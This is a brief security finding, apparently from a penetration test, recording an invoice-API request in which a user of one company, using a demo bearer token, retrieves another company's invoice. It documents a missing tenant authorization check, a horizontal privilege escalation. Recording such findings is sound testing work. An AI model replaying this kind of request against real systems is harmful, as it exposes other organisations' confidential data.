# Horizontal privilege escalation on invoices

| Field | Value |
|---|---|
| Method | GET |
| URL | https://{{DEMO_HOST}}/t/{{TENANT}}/api/invoices/1042 |
| Header | Authorization: Bearer ldg_demo_adaeze_7f3k9q |
| Result | 200, invoice of another company |

Signed in as Adaeze (Kestrel Works). Invoice 1042 is Harbourline Freight's.
